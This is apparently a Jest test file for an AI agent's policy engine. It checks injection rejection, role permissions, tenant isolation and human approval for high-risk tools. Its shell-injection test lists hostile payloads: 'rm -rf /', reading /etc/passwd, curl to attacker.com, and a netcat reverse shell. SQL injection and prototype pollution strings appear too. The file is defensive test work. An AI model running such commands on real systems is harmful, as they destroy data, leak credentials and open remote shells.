import type { ProjectsService } from '../../apps/api/src/modules/projects/projects.service';
import type { TasksService } from '../../apps/api/src/modules/tasks/tasks.service';
import { randomUUID } from 'node:crypto';
import { BadRequestException, ForbiddenException } from '@nestjs/common';
import type { ActorContext, TenantContext } from '@nexora/contracts';
import type { PrismaService } from '@nexora/database';
import { PolicyEngine } from '../../apps/api/src/modules/agents/policy.engine';
import { ToolRegistry } from '../../apps/api/src/modules/agents/tool.registry';
import { WorkspaceSearchTool } from '../../apps/api/src/modules/agents/tools/workspace-search.tool';
import { CreateTaskTool, UpdateTaskTool } from '../../apps/api/src/modules/agents/tools/task-tools';
import {
  CreateCommentTool,
  CreateProjectTool,
  DeleteProjectTool,
  ScheduleMeetingTool,
} from '../../apps/api/src/modules/agents/tools/workspace-mutation-tools';
import {
  GitHubCommentPrTool,
  GitHubCreateIssueTool,
  SendEmailTool,
} from '../../apps/api/src/modules/agents/tools/external-action-tools';

describe('Phase 11 Unit: PolicyEngine & Tool Security Guardrails', () => {
  let policyEngine: PolicyEngine;
  let toolRegistry: ToolRegistry;

  const membershipLookup = jest.fn();
  const mockPrisma = {
    membership: { findFirst: membershipLookup },
    project: {
      findFirst: jest.fn(),
    },
    task: {
      findFirst: jest.fn(),
    },
  } as unknown as PrismaService & {
    project: { findFirst: jest.Mock };
    task: { findFirst: jest.Mock };
  };

  const validTenantAId = randomUUID();
  const validProjectId = randomUUID();
  const validTaskId = randomUUID();

  const tenantA: TenantContext = {
    tenantId: validTenantAId,
    name: 'Tenant Alpha',
    slug: 'tenant-a',
    role: 'ADMIN',
  };

  const actorAdmin: ActorContext = {
    userId: 'user-admin-1',
    name: 'Admin User',
    email: 'admin@nexora.dev',
    role: 'ADMIN',
    permissions: ['agent.execute', 'agent.approve', 'project.create', 'task.create', 'task.update'],
  };

  const actorMember: ActorContext = {
    userId: 'user-member-1',
    name: 'Member User',
    email: 'member@nexora.dev',
    role: 'MEMBER',
    permissions: ['agent.execute', 'task.create'],
  };

  beforeEach(() => {
    jest.clearAllMocks();
    membershipLookup.mockImplementation(({ where }: { where: { userId: string } }) =>
      Promise.resolve({ role: where.userId === actorMember.userId ? 'MEMBER' : 'ADMIN' }),
    );
    mockPrisma.project.findFirst.mockResolvedValue({
      id: validProjectId,
      tenantId: tenantA.tenantId,
    });
    mockPrisma.task.findFirst.mockResolvedValue({ id: validTaskId, tenantId: tenantA.tenantId });

    const searchTool = new WorkspaceSearchTool(mockPrisma);
    const createTaskTool = new CreateTaskTool(mockPrisma);
    const updateTaskTool = new UpdateTaskTool(mockPrisma, {
      update: jest.fn(),
    } as unknown as TasksService);
    const createCommentTool = new CreateCommentTool(mockPrisma);
    const createProjectTool = new CreateProjectTool({
      create: jest.fn(),
    } as unknown as ProjectsService);
    const scheduleMeetingTool = new ScheduleMeetingTool(mockPrisma);
    const sendEmailTool = new SendEmailTool();
    const githubCreateIssueTool = new GitHubCreateIssueTool(mockPrisma);
    const githubCommentPrTool = new GitHubCommentPrTool(mockPrisma);
    const deleteProjectTool = new DeleteProjectTool(mockPrisma);

    toolRegistry = new ToolRegistry(
      searchTool,
      createTaskTool,
      updateTaskTool,
      createCommentTool,
      createProjectTool,
      scheduleMeetingTool,
      sendEmailTool,
      githubCreateIssueTool,
      githubCommentPrTool,
      deleteProjectTool,
    );

    policyEngine = new PolicyEngine(toolRegistry, mockPrisma);
  });

  describe('Malicious Input Detection (SQL, Shell, Prototype Pollution)', () => {
    it('should reject SQL injection attacks in tool inputs', async () => {
      const maliciousSqlInputs = [
        { title: "Normal Task'; DROP TABLE users; --", projectId: validProjectId },
        { title: "Task 1' UNION SELECT * FROM passwords --", projectId: validProjectId },
        { title: 'Normal', description: "1' OR '1'='1" },
      ];

      for (const input of maliciousSqlInputs) {
        await expect(
          policyEngine.evaluateAction('create_task', input, actorAdmin, tenantA),
        ).rejects.toThrow(BadRequestException);
      }
    });

    it('should reject shell command injection attacks in tool inputs', async () => {
      const maliciousShellInputs = [
        { title: 'Task $(rm -rf /)', projectId: validProjectId },
        { title: 'Task `cat /etc/passwd`', projectId: validProjectId },
        { title: 'Task; curl http://attacker.com/leak', projectId: validProjectId },
        { title: 'Task | nc -e /bin/bash 10.0.0.1 4444', projectId: validProjectId },
      ];

      for (const input of maliciousShellInputs) {
        await expect(
          policyEngine.evaluateAction('create_task', input, actorAdmin, tenantA),
        ).rejects.toThrow(BadRequestException);
      }
    });

    it('should reject prototype pollution attempts', async () => {
      const payload1: Record<string, unknown> = { title: 'Safe Title' };
      Object.defineProperty(payload1, '__proto__', {
        value: { admin: true },
        enumerable: true,
      });

      const payload2 = JSON.parse(
        '{"title":"Safe Title","constructor":{"prototype":{"poll":true}}}',
      );

      for (const input of [payload1, payload2]) {
        await expect(
          policyEngine.evaluateAction('create_task', input, actorAdmin, tenantA),
        ).rejects.toThrow(BadRequestException);
      }
    });
  });

  describe('RBAC & Permission Checks', () => {
    it('denies execution after membership revocation despite a cached admin context', async () => {
      membershipLookup.mockResolvedValueOnce(null);
      await expect(
        policyEngine.evaluateAction(
          'create_task',
          { title: 'Task', projectId: validProjectId },
          actorAdmin,
          tenantA,
        ),
      ).rejects.toThrow(ForbiddenException);
    });

    it('should allow tool execution when actor possesses required permission', async () => {
      mockPrisma.project.findFirst.mockResolvedValue({
        id: validProjectId,
        tenantId: tenantA.tenantId,
      });

      const evaluation = await policyEngine.evaluateAction(
        'create_task',
        { title: 'Implement feature', projectId: validProjectId },
        actorMember,
        tenantA,
      );

      expect(evaluation.allowed).toBe(true);
      expect(evaluation.requiresApproval).toBe(false);
    });

    it('should throw ForbiddenException when actor lacks required permission for the tool', async () => {
      await expect(
        policyEngine.evaluateAction(
          'create_project',
          { name: 'Secret Project' },
          actorMember, // lacks 'project.create'
          tenantA,
        ),
      ).rejects.toThrow(ForbiddenException);
    });
  });

  describe('Tenant Boundary & Cross-Tenant Entity Isolation', () => {
    it('should reject tool input referencing a project belonging to another tenant', async () => {
      mockPrisma.project.findFirst.mockResolvedValue(null); // Not found in tenantA

      await expect(
        policyEngine.evaluateAction(
          'create_task',
          { title: 'Cross Tenant Task', projectId: validProjectId },
          actorAdmin,
          tenantA,
        ),
      ).rejects.toThrow(ForbiddenException);
    });

    it('should reject tool input referencing a task belonging to another tenant', async () => {
      mockPrisma.task.findFirst.mockResolvedValue(null); // Not found in tenantA

      await expect(
        policyEngine.evaluateAction(
          'update_task',
          { taskId: validTaskId, status: 'IN_PROGRESS' },
          actorAdmin,
          tenantA,
        ),
      ).rejects.toThrow(ForbiddenException);
    });
  });

  describe('Schema Validation & Safe Tool Execution Guardrails', () => {
    it('should reject malformed tool inputs that violate the Zod schema', async () => {
      await expect(
        policyEngine.evaluateAction(
          'create_task',
          { title: '' }, // empty title violates min(1)
          actorAdmin,
          tenantA,
        ),
      ).rejects.toThrow(BadRequestException);
    });

    it('should flag high-risk tools as requiring human approval', async () => {
      const evaluation = await policyEngine.evaluateAction(
        'send_email',
        {
          to: 'client@partner.com',
          subject: 'Weekly Status Report',
          body: 'Here is the summary of sprint deliverables.',
        },
        actorAdmin,
        tenantA,
      );

      expect(evaluation.allowed).toBe(true);
      expect(evaluation.requiresApproval).toBe(true);
      expect(evaluation.tool.riskLevel).toBe('HIGH');
    });
  });
});
